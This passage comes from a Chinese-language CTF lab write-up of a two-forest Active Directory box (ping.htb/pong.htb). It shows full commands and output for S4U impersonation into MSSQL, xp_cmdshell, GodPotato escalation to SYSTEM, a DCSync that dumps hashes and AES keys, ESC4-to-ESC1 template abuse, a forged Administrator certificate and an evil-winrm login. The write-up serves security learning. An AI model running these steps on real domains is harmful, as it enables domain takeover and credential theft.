Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Impersonating c.adam
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in c.adam@mssqlsvc_dc2.pong.htb@PONG.HTB.ccache
```

用这张票连 MSSQL 时只把这个 ccache 设为 KRB5CCNAME，别混入 c.carlssen 之前留下的其他服务票，不然 impacket 的 AnySPN 可能会拿旧票改个 SPN 硬用导致登录失败；这里 SPN 和票面服务正好对得上

## 7.3 连接 MSSQL 并开启 xp_cmdshell

```
┌──(root㉿kali)-[~]
└─# export KRB5CCNAME='/root/c.adam@mssqlsvc_dc2.pong.htb@PONG.HTB.ccache'

┌──(root㉿kali)-[~]
└─# proxychains4 -q impacket-mssqlclient -k -no-pass -windows-auth dc2.pong.htb
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC2): Line 1: Changed database context to 'master'.
[*] INFO(DC2): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server (160 3232)
[!] Press help for extra shell commands
SQL (pong\C.Adam  dbo@master)> enable_xp_cmdshell
INFO(DC2): Line 196: Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
INFO(DC2): Line 196: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL (pong\C.Adam  dbo@master)> xp_cmdshell whoami
output
------------
pong\svc_sql

NULL
```

连上后提示符是 `SQL (pong\C.Adam dbo@master)`，说明 c.adam 在 Database Admins 里，是数据库 sysadmin，所以能 `enable_xp_cmdshell`。`xp_cmdshell` 执行命令的身份不是 c.adam，而是 SQL Server 的服务账户 `pong\svc_sql`，这一步等于拿到了 svc_sql 的命令执行权限

## 7.4 用 GodPotato 从 svc_sql 提权到 SYSTEM

svc_sql 有 `SeImpersonatePrivilege`，属于经典的土豆家族提权条件。先把 `GodPotato-NET4.exe` 传到 DC2 的 `C:\ProgramData\gp.exe`，因为通过 xp_cmdshell 执行时身份是 svc_sql 而不是上传文件的 c.carlssen，所以给 Everyone 读和执行权限，然后通过 xp_cmdshell 调 GodPotato，利用 DCOM/RPCSS 拿到 SYSTEM token

```
SQL (pong\C.Adam  dbo@master)> xp_cmdshell C:\ProgramData\gp.exe -cmd "whoami"
output
--------------------------------------------------------------------------------
[*] CombaseModule: 0x140708186226688
[*] DispatchTable: 0x140708188813640
[*] UseProtseqFunction: 0x140708188106272
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\6514e7f1-90ab-4d70-9cff-742dae1fe02e\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00001c02-0e38-ffff-e14b-bdc9f1bc62d7
[*] DCOM obj OXID: 0x8d7d8b9c34e96e78
[*] DCOM obj OID: 0x2fdfffb9da3454e3
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 888 Token:0x752  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 3496
nt authority\system
NULL
SQL (pong\C.Adam  dbo@master)>
```

![](asert/11a29f233329cff0f50eb442d85e73dc.png)

到这里 DC2 已经是 SYSTEM 了，但我们的最终目标还是 ping 的 root.txt，所以接下来要从 pong 域找一座跨回 ping 的桥，而不是停在 DC2

当时拿下DC2我以为打完了，居然还没完

# 8 跨林回 ping：DCSync r.martinelli 到 ESC4

## 8.1 把 c.carlssen 加入 DC2 本地管理员组

拿到 SYSTEM 后还得回到有域控权限的账户上做 DCSync，先在 MSSQL 里把 c.carlssen 加进 DC2 的本地管理员组：

```
SQL (pong\C.Adam  dbo@master)> xp_cmdshell C:\ProgramData\gp.exe -cmd "net localgroup administrators c.carlssen /add"
output
--------------------------------------------------------------------------------
[*] CombaseModule: 0x140708186226688
[*] DispatchTable: 0x140708188813640
[*] UseProtseqFunction: 0x140708188106272
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\c3b6fea2-fc1a-4279-b9d7-efab6db8d068\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00001802-0a70-ffff-4fdf-dac73be21e98
[*] DCOM obj OXID: 0xa133cbdbceb288dc
[*] DCOM obj OID: 0xd9f8cf4a1c033167
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 888 Token:0x752  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 3452
The command completed successfully.
NULL
NULL
SQL (pong\C.Adam  dbo@master)>
```

输出最后 `The command completed successfully.` 说明已经加进去了，GodPotato 在这里再次以 SYSTEM 身份执行 `net localgroup`，把 c.carlssen 塞进了 DC2 的本地管理员组

注意加完组以后旧的 TGT 里没有这个新组成员，必须删掉 ccache 重新拿票，不然 DCSync 还是会被拒绝。DC2 是域控，本地管理员组对应 `BUILTIN\Administrators`，c.carlssen 拿到新票后就有权限调用 DRSUAPI 导出域内用户的密钥

## 8.2 刷新票据并 DCSync r.martinelli

```
┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# rm -f /root/c.carlssen.ccache

┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# export KRB5CCNAME=/root/c.carlssen.ccache

┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# sudo /root/synctime.sh
DC time: 2026-12-20T21:44:28
Sun Dec 20 09:44:28 PM UTC 2026
Sun Dec 20 09:44:28 PM UTC 2026

┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# proxychains4 -q kinit 'c.carlssen@PONG.HTB'
Password for c.carlssen@PONG.HTB:

┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# klist
Ticket cache: FILE:/root/c.carlssen.ccache
Default principal: c.carlssen@PONG.HTB

Valid starting       Expires              Service principal
12/20/2026 16:44:38  12/21/2026 02:44:38  krbtgt/PONG.HTB@PONG.HTB
        renew until 12/21/2026 16:44:30

┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# proxychains4 -q impacket-secretsdump -k -no-pass -just-dc-user r.martinelli \
    'pong.htb/c.carlssen@dc2.pong.htb'
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
R.Martinelli:1124:aad3b435b51404eeaad3b435b51404ee:d60fc26a0569b953a5cebd1392232630:::
[*] Kerberos keys grabbed
R.Martinelli:aes256-cts-hmac-sha1-96:61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98
R.Martinelli:aes128-cts-hmac-sha1-96:14f94b4b3deaabde802460945a2079e9
R.Martinelli:des-cbc-md5:8c437f1f578f3b3b
[*] Cleaning up...

┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# proxychains4 -q impacket-getTGT 'pong.htb/r.martinelli' \
    -aesKey 61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98 \
    -dc-ip 192.168.2.2
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in r.martinelli.ccache

┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# export KRB5CCNAME=/root/r.martinelli.ccache
```

为什么只导 r.martinelli 的密钥而不是全量？我们的最终目标是 ping 的 root.txt，现在已经在 pong 域拿到 SYSTEM，需要找一座从 pong 跨林回 ping 的桥。ping 域的 ForeignSecurityPrincipals 里有一个外域 SID `S-1-5-21-2410575906-3092493790-2123333151-1124`，RID 1124 对应 pong 的 r.martinelli，它同时是 ping 域 `CA Managers` 组的成员，而 CA Managers 对 ADCS 模板有写权限，所以 r.martinelli 就是回到 ping 的关键用户，只需要 DCSync 它一个人的 AES256 key

这里也踩了个路径坑：`impacket-getTGT` 是在 Stowaway 目录下跑的，票保存成了当前目录的 `r.martinelli.ccache`，而后面 export 的是 `/root/r.martinelli.ccache`，所以 kvno 一直找不到票；把票复制到 /root 再 export 就好了

## 8.3 用 r.martinelli 预热跨林 LDAP 票并枚举模板

```
┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# cp /home/kali/Desktop/Stowaway/r.martinelli.ccache /root/r.martinelli.ccache

┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# export KRB5CCNAME=/root/r.martinelli.ccache

┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# proxychains4 -q kvno ldap/DC1.ping.htb
ldap/DC1.ping.htb@PING.HTB: kvno = 7

┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# export PATH="/root/.local/bin:$PATH"

┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# proxychains4 -q bloodyAD --host dc1.ping.htb -d ping.htb -k get writable

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=ping,DC=htb
permission: WRITE

distinguishedName: CN=S-1-5-21-2410575906-3092493790-2123333151-1124,CN=ForeignSecurityPrincipals,DC=ping,DC=htb
permission: WRITE

distinguishedName: CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb
permission: WRITE
OWNER: WRITE
DACL: WRITE

distinguishedName: DC=ping.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=ping,DC=htb
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.ping.htb,CN=MicrosoftDNS,DC=ForestDnsZones,DC=ping,DC=htb
permission: CREATE_CHILD
```

r.martinelli 的 TGT 是 PONG 域签发的，访问 ping 的 LDAP 时直接用 bloodyAD 会报 `KDC_ERR_WRONG_REALM`，因为工具不会自己跟跨林 referral；用系统 Kerberos 的 `kvno ldap/DC1.ping.htb` 预热后，ccache 里有了 referral TGT 和 `ldap/DC1.ping.htb@PING.HTB` 服务票，bloodyAD 就能直接查 ping 的 ACL 了

`get writable` 里除了默认的 FSP 项和 DNS 区，最显眼的是 `CN=SmartcardAuthentication,...` 模板有 `WRITE / OWNER / DACL`，这就是 ESC4：对证书模板有写权限，可以把它改成 ESC1 配置。这里不是去打 CA 本身，CA 的 ManageCa/ManageCertificates 权限只在管理员组手里，模板 ACL 才是 r.martinelli 通过 CA Managers 拿到的入口

## 8.4 给 c.roberts 授予模板 GenericAll

接着用 r.martinelli 给 c.roberts 对这个模板加 GenericAll，选 c.roberts 是因为它是 ping 本地用户，前面已经有 TemporaryWinRM 证书登录的经验，用它申请新证书不需要处理跨林认证的麻烦；GenericAll 同时包含模板的写权限和 Enroll 注册权限，后面改模板和申请证书都用它

```
┌──(root㉿kali)-[~]
└─# export KRB5CCNAME=/root/r.martinelli.ccache

┌──(root㉿kali)-[~]
└─# export PATH="/root/.local/bin:$PATH"

┌──(root㉿kali)-[~]
└─# TEMPLATE='CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb'

┌──(root㉿kali)-[~]
└─# SID='S-1-5-21-750635624-2058721901-1932338391-2617'

┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD --host dc1.ping.htb -d ping.htb -k add genericAll "$TEMPLATE" "$SID"
[+] S-1-5-21-750635624-2058721901-1932338391-2617 has now GenericAll on CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb
```

# 9 ESC4 转 ESC1：伪造 Administrator 证书拿 root.txt

权限给完以后切回 c.roberts 的证书 ccache，把 SmartcardAuthentication 模板改成 ESC1 配置，然后申请 Administrator 证书、做 PKINIT、登 DC1

## 9.1 把 SmartcardAuthentication 改成 ESC1 模板

```
┌──(root㉿kali)-[~]
└─# export KRB5CCNAME=/root/c.roberts-cert.ccache

┌──(root㉿kali)-[~]
└─# sudo /root/synctime.sh
DC time: 2026-12-20T21:52:01
Sun Dec 20 09:52:01 PM UTC 2026
Sun Dec 20 09:52:01 PM UTC 2026

┌──(root㉿kali)-[~]
└─# certipy template -k -no-pass -u c.roberts@ping.htb \
    -dc-ip 10.129.245.56 -dc-host dc1.ping.htb \
    -target dc1.ping.htb -target-ip 10.129.245.56 \
    -template SmartcardAuthentication -write-default-configuration
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Saving current configuration to 'SmartcardAuthentication.json'
[*] Wrote current configuration for 'SmartcardAuthentication' to 'SmartcardAuthentication.json'
[*] Updating certificate template 'SmartcardAuthentication'
[*] Replacing:
[*]     nTSecurityDescriptor: b'\x01\x00\x04\x9cD\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x14\x00\x00\x00\x02\x000\x00\x02\x00\x00\x00\x00\x00\x14\x00\xff\x01\x0f\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00\x00\x00\x14\x00\x94\x00\x02\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00\x01\x01\x00\x00\x00\x00\x00\x05\x0b\x00\x00\x00'
[*]     flags: 66104
[*]     pKIDefaultKeySpec: 2
[*]     pKIKeyUsage: b'\x86\x00'
[*]     pKIMaxIssuingDepth: -1
[*]     pKICriticalExtensions: ['2.5.29.19', '2.5.29.15']
[*]     pKIExpirationPeriod: b'\x00@9\x87.\xe1\xfe\xff'
[*]     pKIExtendedKeyUsage: ['1.3.6.1.5.5.7.3.2']
[*]     pKIDefaultCSPs: ['2,Microsoft Base Cryptographic Provider v1.0', '1,Microsoft Enhanced Cryptographic Provider v1.0']
[*]     msPKI-Enrollment-Flag: 0
[*]     msPKI-Private-Key-Flag: 16
[*]     msPKI-Certificate-Name-Flag: 1
[*]     msPKI-Certificate-Application-Policy: ['1.3.6.1.5.5.7.3.2']
Are you sure you want to apply these changes to 'SmartcardAuthentication'? (y/N): y
[*] Successfully updated 'SmartcardAuthentication'
```

![](asert/0bca842254171598db26102d98cfe67f.png)
这一段的配置改动是 ESC4 转 ESC1 的核心：`certipy template -write-default-configuration` 把 SmartcardAuthentication 重置成了默认脆弱配置，其中 `msPKI-Certificate-Name-Flag: 1` 表示允许请求者自己指定 Subject/SAN，同时 `nTSecurityDescriptor` 被重写成 Authenticated Users 完全控制，所以 c.roberts 无需额外赋权就能注册；模板原本就带 Client Authentication EKU、不要求管理员审批和授权签名，这几个条件凑齐以后它就是标准的 ESC1模板

## 9.2 用 c.roberts 申请 Administrator 证书

```
┌──(root㉿kali)-[~]
└─# certipy req -k -no-pass -u c.roberts@ping.htb \
    -dc-ip 10.129.245.56 -dc-host dc1.ping.htb \
    -target dc1.ping.htb -target-ip 10.129.245.56 \
    -ca ping-DC1-CA -template SmartcardAuthentication \
    -upn Administrator@ping.htb \
    -sid 'S-1-5-21-750635624-2058721901-1932338391-500'
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 19
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@ping.htb'
[*] Certificate object SID is 'S-1-5-21-750635624-2058721901-1932338391-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

![](asert/f8d960195f6b3dbe5f3a2632664fdb31.png)

申请时用了 `-upn Administrator@ping.htb` 和 `-sid S-1-5-21-750635624-2058721901-1932338391-500`，UPN 让证书的身份指向 Administrator，`-sid ...-500` 是因为域里启用了强证书映射，KDC 在 PKINIT 时会比对证书里的 Security Extension SID 和 AD 账户的 objectSid，Administrator 的 RID 是 500，证书里必须嵌入同一个 SID 才能映射成功，少了这个 `-sid` 即使拿到了证书也可能过不了映射

## 9.3 PKINIT 换取 Administrator 的 TGT

```
┌──(root㉿kali)-[~]
└─# certipy auth -pfx administrator.pfx -dc-ip 10.129.245.56 -domain ping.htb -username Administrator
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator@ping.htb'
[*]     SAN URL SID: 'S-1-5-21-750635624-2058721901-1932338391-500'
[*]     Security Extension SID: 'S-1-5-21-750635624-2058721901-1932338391-500'
[*] Using principal: 'administrator@ping.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@ping.htb': aad3b435b51404eeaad3b435b51404ee:63905deb12b527aadfdbc26d3f423eff

┌──(root㉿kali)-[~]
└─# export KRB5CCNAME=/root/administrator.ccache

┌──(root㉿kali)-[~]
└─# klist
Ticket cache: FILE:/root/administrator.ccache
Default principal: administrator@PING.HTB

Valid starting       Expires              Service principal
12/20/2026 16:53:06  12/21/2026 02:53:06  krbtgt/PING.HTB@PING.HTB
        renew until 12/21/2026 16:53:06
```

`certipy auth` 输出里 SAN UPN、SAN URL SID 和 Security Extension SID 都是 Administrator/-500，说明证书里的身份和 SID 都正确嵌进去了；PKINIT 成功拿到 `administrator.ccache`，也反过来验证了强证书映射这一关通过了

## 9.4 登录 DC1 读取 root.txt

```
┌──(root㉿kali)-[~]
└─# evil-winrm -i dc1.ping.htb -r ping.htb

Evil-WinRM shell v3.7

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint

*Evil-WinRM* PS C:\Users\Administrator\Documents>
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
ping\administrator
*Evil-WinRM* PS C:\Users\Administrator\Documents> type C:\Users\Administrator\Desktop\root.txt
1c78bb9692908ccde63a5a7bb0e84918
*Evil-WinRM* PS C:\Users\Administrator\Documents>
```

到这里 `whoami` 已经是 `ping\administrator`，`root.txt`也读出来了😭

![](asert/e46e42bea7c186dbe40b38642a9f8d55.png)
# 10 复盘

回头看整条链，这题没有哪个单独的高危漏洞，考的是把多个正常功能和配置弱点串起来：开局 NTLM/RC4 全禁，逼着全程用 Kerberos 和 AES；第一步靠 ADCS ESC13 的颁发策略把空组 SID 塞进 PAC 拿到 DC1 WinRM；进 DC1 后发现双网卡和 JEA restricted 端点，再用 Stowaway 进内网打 DC2；跨林部分利用组 Owner 的隐式 WriteDACL 接管 gMSA Managers，改作用域加外域成员读 Pong_gMSA$ 的密码，算出 AES256 后借 JEA 弱配置读历史拿到 c.carlssen；回到 DC2 用 GenericWrite 做 RBCD 借 Pong_gMSA$ 冒充 c.adam 进 MSSQL，xp_cmdshell 加 GodPotato 到 SYSTEM，最后只 DCSync r.martinelli 这一座跨林桥，用 ESC4 改 ESC1 伪造 Administrator 证书拿 root，总结就是靶机很好，学到了很多😭

过程中最耽误时间的其实不是漏洞利用，而是环境问题：虚拟机时间和 DC 差 8 小时、VMware 自动对时一直把时间拉回去，还有跨林票据不会自动跟 referral、ccache 路径和旧票导致各种假报错，以及安装工具时 Python 版本和 venv PATH 互相打架。把这些坑记下来以后碰到双林、多网卡、禁 NTLM/RC4 的 AD 题会顺很多，因为我是边打边写，所以票据过期问题很严重，后面写了个sh强制拉时间就还行

